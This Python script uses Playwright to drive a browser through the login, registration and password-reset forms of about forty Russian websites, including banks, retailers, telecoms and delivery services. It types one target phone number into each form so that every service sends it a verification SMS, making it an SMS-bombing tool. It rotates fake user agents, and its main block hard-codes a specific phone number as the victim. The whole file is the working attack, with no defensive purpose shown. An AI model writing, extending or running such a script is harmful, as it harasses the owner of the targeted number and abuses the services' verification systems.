from playwright.sync_api import sync_playwright
from time import sleep
from fake_useragent import FakeUserAgent



class Sender:
    def __init__(self, phone: str, headless: bool = False) -> None:
        self._phone = phone
        self.headless = headless
        self.browser = sync_playwright().start().chromium.launch(headless=headless)
        self.fakeuseragent = FakeUserAgent()
        self.userAgent = lambda: self.fakeuseragent.random
        self.page = self.browser.new_page()
        self.page.set_viewport_size({"width": 1600, "height": 900})
    

    def _sendSMSByAllServices(self):
        for name, obj in vars(Sender).items():
            if "_" not in name:
                self.browser.new_context(user_agent=self.userAgent())
                obj(self)
                print(f"SENDED {name}")
                # exec(f'self.{name}()', globals())
        
    
    def mtsbank(self):
        self.page.goto("https://sso.mtsbank.ru/login/mtsmoney/auth/")
        self.page.locator('#phone').type(self._phone[1:])
        self.page.locator('//*[@id="app"]/div[1]/main/form/button').click()
    
    def profi(self):
        self.page.goto("https://profi.ru/cabinet/login/", wait_until='domcontentloaded')
        self.page.locator('//*[@id="__next"]/div/div/main/div/div/div[2]/div/div/form/div/div/input').type(self._phone[1:])
        self.page.locator('//*[@id="__next"]/div/div/main/div/div/div[2]/div/div/form/button').click()
        
    def sunlight(self):
        self.page.goto('https://sunlight.net/profile/login/', wait_until='domcontentloaded')
        self.page.locator('//*[@id="login-block"]/div/div/div/div/form/div[3]/input').type(self._phone[1:])
        self.page.locator('//*[@id="login-block"]/div/div/div/div/form/button').click()
        
    def citilink(self):
        self.page.goto('https://www.citilink.ru', wait_until='domcontentloaded')
        self.page.locator('//html/body/div[2]/div/div[2]/div/div[2]/div/div/div[2]/div[2]/div[1]/div').click()
        self.page.locator('//html/body/div[4]/div/div/div/div/form/div/div[1]/div[2]/div[1]/div/div/label/input').type(self._phone[1:])
        self.page.locator('//html/body/div[4]/div/div/div/div/form/div/div[1]/div[2]/div[2]/button').click()
        
    def raiffeisen(self):
        self.page.goto('https://online.raiffeisen.ru/login/main', wait_until='domcontentloaded')
        self.page.locator('//html/body/root-page/div/div/div/base-main-page/div/div/login-page/div/login-main-page/div/div/login-refresh/login-step-first/div/ro-input/div[2]/input').type(self._phone)
        self.page.locator('//html/body/root-page/div/div/div/base-main-page/div/div/login-page/div/login-main-page/div/div/login-refresh/login-step-first/div/ro-button[1]/button').click()
        
    def growfood(self):
        self.page.goto('https://growfood.pro', wait_until='domcontentloaded')
        self.page.locator('//*[@id="navbar"]/div/div[6]').click()
        self.page.locator('//*[@id="app"]/div[2]/div/div[2]/form/div[3]/input').type(self._phone[1:])
        self.page.locator('//*[@id="app"]/div[2]/div/div[2]/form/button').click()
        
    def letu(self):
        self.page.goto('https://www.letu.ru', wait_until='domcontentloaded')
        self.page.locator('//*[@id="header"]/div[2]/div/div/div[3]/a/div[1]/div').click()
        self.page.locator('//html/body/div[2]/div[2]/div/div/div/div/div[2]/form/div[1]/div/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div[2]/div[2]/div/div/div/div[2]/span/form/div/button').click()
    
    def mosmetro(self):
        self.page.goto('https://auth.mosmetro.ru/signin', wait_until='domcontentloaded')
        self.page.locator('//*[@id="tel"]').type(self._phone)
        self.page.locator('//html/body/app-root/main/div/app-sign-in/div/div[1]/div/div[1]/app-wrap-with-title-desc/div/div/form/div[2]/button').click()
        
    def uteka(self):
        self.page.goto('https://uteka.ru', wait_until='domcontentloaded')
        self.page.locator('//*[@id="layout"]/div[7]/div[3]/div/div[2]/a[3]').click()
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/div[1]/button').click()
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/form/div/div/a').click()
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/form/div/label/div[2]/div/span/input').type(self._phone[1:])
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/form/div/button').click()
        self.page.reload()
        self.page.locator('//*[@id="layout"]/div[7]/div[3]/div/div[2]/a[3]').click()
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/div[2]/a').click()
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/form/div/label[1]/div[2]/div/span/input').type("Залупан Иванович")
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/form/div/label[2]/div[2]/div/span/input').type(self._phone[1:])
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/form/div/label[3]/div[2]/div/span/input').type('daskdsla@gmail.com')
        self.page.locator('//*[@id="layout"]/div[12]/div/div[2]/div/form/div/button').click()
    
    def elementaree(self):
        self.page.goto('https://elementaree.ru/auth/', wait_until='domcontentloaded')
        self.page.locator('//*[@id="telephone"]').type(self._phone[1:])
        self.page.locator('//*[@id="mobile-auth"]/div/div[1]/div[2]/div[3]/button').click()

    def x5id(self):
        self.page.goto('https://id.x5.ru/auth/realms/ssox5id/protocol/openid-connect/auth?client_id=tcx_web&redirect_uri=https://www.perekrestok.ru/x5id-success&response_mode=query&response_type=code&scope=openid%20offline_access')
        self.page.locator('//*[@id="username"]').type(self._phone[1:])
        self.page.locator('//*[@id="fake_submit_button"]').click()

    
    def tsum(self):
        self.page.goto('https://www.tsum.ru', wait_until='domcontentloaded')
        self.page.locator('//html/body/div[1]/header/div/div/div[1]/div[3]/ul/li[2]').click()
        self.page.locator('//html/body/div[7]/div/div/div/div/div/section[2]/div[2]/div/input').type(self._phone[1:])

    def sibirkoleso(self):
        self.page.goto('https://sibirkoleso.ru/auth/', wait_until='domcontentloaded')
        self.page.locator('//*[@id="phone"]').type(self._phone[1:])
        
    def okko(self):
        self.page.goto('https://okko.tv/login', wait_until='domcontentloaded')
        self.page.locator('//html/body/div[1]/div/div[1]/div/section/main/div/section/div[3]/form/div[1]/div/div[1]/label/input').type(self._phone[1:])
        self.page.locator('//html/body/div[1]/div/div[1]/div/section/main/div/section/div[3]/form/div[2]/button').click()
    
    def kuper(self):
        self.page.goto('https://kuper.ru/', wait_until='domcontentloaded')
        self.page.locator('//html/body/div[1]/div[2]/div/header/div/div[2]/div/div[5]/div/button').click()
        self.page.locator('//html/body/div[1]/div[3]/div[2]/div/div/div[2]/div/form/div[1]/input').type(self._phone[1:])
        self.page.locator('//html/body/div[1]/div[3]/div[2]/div/div/div[2]/div/form/button').click()
    
    def dodo(self):
        self.page.goto('https://dodopizza.ru/', wait_until="domcontentloaded")
        self.page.locator('//html/body/div[2]/div/div[2]/div/div/div/div[2]/div/div/div/a[1]').click()
        self.page.locator('//html/body/div[1]/header/div[2]/button').click()
        self.page.locator('//html/body/div[2]/div/div[2]/div/div[2]/label/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div[2]/div/div[2]/div/div[3]/button').click()
    
    def stolichki(self):
        self.page.goto('https://stolichki.ru/', wait_until="domcontentloaded")
        self.page.locator('//*[@id="pop-advertisement"]/button').click()
        self.page.locator("//html/body/div[1]/header/div[4]/div[1]/div/div/button[3]").click()
        self.page.locator('//html/body/div[1]/div[6]/div[2]/div[4]/div/div/form/label[1]/input').type(self._phone[1:])
        self.page.locator('//html/body/div[1]/div[6]/div[2]/div[4]/div/div/form/button[1]').click()
        sleep(0.25)
    
    def krasnoeIBeloe(self):
        self.page.goto('https://krasnoeibeloe.ru/auth/?forgot_password=yes', wait_until='domcontentloaded')
        self.page.locator('//*[@id="age_popup_container"]/div[2]/div[2]/a[1]').click()
        self.page.locator('//html/body/div[1]/div/div[2]/div/div[2]/div[1]/form/div/div[1]/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div[1]/div/div[2]/div/div[2]/div[1]/form/div/div[3]/input').click()
        self.page.goto('https://krasnoeibeloe.ru/auth/?register=yes', wait_until="domcontentloaded")
        self.page.locator('//html/body/div[1]/div/div[2]/div/div[2]/div/form/div/div[1]/div[4]/div/div[2]/input').type(self._phone[1:])
        self.page.locator('//*[@id="regform"]/div/div[1]/div[4]/div/div/a').click()
    
    def petrovich(self):
        self.page.goto('https://petrovich.ru/', wait_until="domcontentloaded")
        self.page.locator('//html/body/div[2]/div[2]/header/div[2]/div[1]/nav/div[1]/a').click()
        self.page.locator('//html/body/div[7]/div/div/div[2]/div[2]/div/div[1]/div/nav/button[2]').click()
        self.page.locator('//html/body/div[7]/div/div/div[2]/div[2]/div/div[2]/div[2]/form/div[2]/div/div/label/input').type(self._phone)
        self.page.locator('//html/body/div[7]/div/div/div[2]/div[2]/div/div[2]/div[2]/form/a').click()
        
        self.page.locator('//html/body/div[6]/div/div/div[2]/div[2]/div/div[2]/div[2]/form/button[2]').click()
        self.page.locator('//html/body/div[6]/div/div/div[2]/div[2]/form/div[1]/div/div/label/input').type('daskdsla@gmail.com')
        self.page.locator('//html/body/div[6]/div/div/div[2]/div[2]/form/div[2]/div/div/label/input').type(self._phone)
        self.page.locator('//html/body/div[6]/div/div/div[2]/div[2]/form/a').click()
    
    def brandshop(self):
        self.page.goto('https://brandshop.ru', wait_until="domcontentloaded")
        self.page.locator('//html/body/div/div/div/header/div/div[2]/div/div[3]/div[4]/button').click()
        self.page.locator('//html/body/div/div/div/header/div/div[2]/div/div[3]/div[4]/div/div/div/div/div[2]/div/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div/div/div/header/div/div[2]/div/div[3]/div[4]/div/div/div/div/div[3]/button').click()
        
    def burgerkingrus(self):
        self.page.goto('https://burgerkingrus.ru/', wait_until='domcontentloaded')
        self.page.locator('//html/body/div[1]/header/div/div[2]/div[2]/button').click()
        self.page.locator('//html/body/div[1]/header/div/div[3]/div').click()
        self.page.locator('//html/body/dialog/div[1]/div[3]/div/input').type(self._phone[1:])
        self.page.locator('//html/body/dialog/div[1]/div[5]').click()
    
    def obrkarta(self):
        self.page.goto('https://lk.obrkarta.ru/auth', wait_until="domcontentloaded")
        self.page.locator('//html/body/div[1]/div[1]/div[1]/div/div[3]/div[1]/div/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div[1]/div[1]/div[1]/div/div[3]/div[2]').dblclick()
        
    def flowwow(self):
        self.page.goto('https://flowwow.com/', wait_until="domcontentloaded")
        self.page.locator('//html/body/div[1]/div/div/header/div/header/div[1]/div[2]/div[3]/div/div').click()
        self.page.locator('//html/body/div[1]/div/div/div[3]/div/div/div/section/div[3]/div/div[2]/div[2]/span').click()
        self.page.locator('//html/body/div[1]/div/div/div[2]/div/div/div/div/div[1]/div[3]/div[2]/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div[1]/div/div/div[2]/div/div/div/div/div[1]/div[3]/div[3]/button').click()
    
    def zhivika(self):
        self.page.goto('https://zhivika.ru/', wait_until='domcontentloaded', timeout=30000)
        sleep(1)
        self.page.evaluate("window.stop()")
        self.page.locator('//html/body/div[1]/div[2]/div/header/div/div[2]/a[1]/div/span').click()
        self.page.locator("//html/body/div[1]/div[1]/div/div[2]/div/div[2]/form/div/div/div/div/input").type(self._phone[1:])
        self.page.locator("//html/body/div[1]/div[1]/div/div[2]/div/div[3]/div").click()
        
    def muiz(self):
        self.page.goto('https://miuz.ru/', wait_until='domcontentloaded')
        sleep(1)
        self.page.evaluate("window.stop()")
        self.page.locator('//html/body/div[1]/div/header/div[1]/div/div[4]/button[2]').click()
        self.page.locator('//html/body/div[3]/div[2]/div/div/div[2]/div[1]/form/div[1]/label/input').type(self._phone[1:])
        self.page.locator('//html/body/div[3]/div[2]/div/div/div[2]/div[1]/form/button').click()
        
    def loverepublic(self):
        self.page.goto('https://loverepublic.ru/login/')
        self.page.locator('//html/body/div[2]/div/main/div/section/form/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div[2]/div/main/div/section/form/button/span').click()
        
    def obi(self):
        self.page.goto('https://obi.ru/')
        self.page.locator('//html/body/div[2]/header/div[1]/div/div[2]/nav/div[2]/button').click()
        self.page.locator('//html/body/div[3]/div/div/div/div/form/div/div[2]/input').type(self._phone[1:])
        self.page.locator('//html/body/div[3]/div/div/div/div/form/button').click()

    def wink(self):
        self.page.goto('https://wink.ru/')
        self.page.locator('//html/body/div/div[1]/header/div/div/div[3]/div/button').click()
        self.page.locator('//html/body/div[4]/div/div/div/div/ul/li[1]/button').click()
        self.page.locator('//html/body/div[4]/div/div/div/div/div[2]/button').click()
        self.page.locator('//html/body/div[4]/div/div/div/div[1]/form/div/div[2]/div/input').type(self._phone[1:])
        self.page.locator('//html/body/div[4]/div/div/div/div[1]/form/button').click()

    def sutochno(self):
        self.page.goto('https://sutochno.ru/?auth=1')
        self.page.locator('//html/body/div[1]/div/div[1]/div[1]/div[2]/div[3]/span/div/div/div/div/div[2]/div[1]/div/input').type(self._phone)
        self.page.locator('//html/body/div[1]/div/div[1]/div[1]/div[2]/div[3]/span/div/div/div/div/div[2]/div[2]/button').click()

    def wildberries(self):
        self.page.goto('https://www.wildberries.ru/security/login')
        self.page.evaluate("window.stop()")
        self.page.locator('//html/body/div[1]/main/div[2]/div[2]/div[2]/div/div/form/div/div[1]/div/div[2]/input').type(self._phone[1:])
        self.page.locator('//html/body/div[1]/main/div[2]/div[2]/div[2]/div/div/form/div/button').click()
    
    def megafon(self):
        self.page.goto('https://lk.megafon.ru/login')
        self.page.locator('//html/body/div/div/div/div/div/div/div[1]/div[1]/div/div/div[1]/div[2]/form/div/div/div/div/div[1]/input').type(self._phone[1:])
        self.page.locator('//html/body/div/div/div/div/div/div/div[1]/div[1]/div/div/div[1]/div[2]/form/div/button').click()
        
    def vivadengi(self):
        self.page.goto("https://cabinet.vivadengi.ru/phone-number")
        self.page.evaluate("window.stop()")
        self.page.locator('//html/body/div/div[2]/div/main/div/div/form/div/div/div[2]/div/div/span/input').fill(self._phone[1:])
        self.page.locator('//html/body/div/div[2]/div/main/div/div/form/button').click()
        
    def avito(self):
        self.page.goto('https://www.avito.ru/#registration')
        self.page.evaluate("window.stop()")
        self.page.locator('//html/body/div[5]/div/div/div/div/div/div/div/div/div/div[2]/div/button').click()
        self.page.locator('//html/body/div[5]/div/div/div/div/div/div/div/form/div/div/label/div/div/input').fill(self._phone[1:])
        self.page.locator('//html/body/div[5]/div/div/div/div/div/div/div/form/div/button').click()
        self.page.goto('https://www.avito.ru/#restore')
        self.page.evaluate("window.stop()")
        self.page.locator('//html/body/div[5]/div/div/div/div/div/div/div/form/div/label/div/div/input').fill(self._phone)
        self.page.locator('//html/body/div[5]/div/div/div/div/div/div/div/form/button').click()
    
    def petshop(self):
        self.page.goto('https://www.petshop.ru/#popup=phone-auth')
        self.page.locator('//html/body/div[15]/div[3]/div/div/div/div/div[1]/form/div/fieldset/div[1]/span/span/div/div/input').fill(self._phone[1:])
        self.page.locator('//html/body/div[15]/div[3]/div/div/div/div/div[1]/form/button').click()




if __name__ == "__main__":
    # count = 0
    # for name, _ in vars(Bomb).items():
    #     if "_" not in name:
    #         print('Name: ' + name)
    #         count += 1
    # print(count)
    bombaleylo = Sender("79257170095", False)
    bombaleylo._sendSMSByAllServices()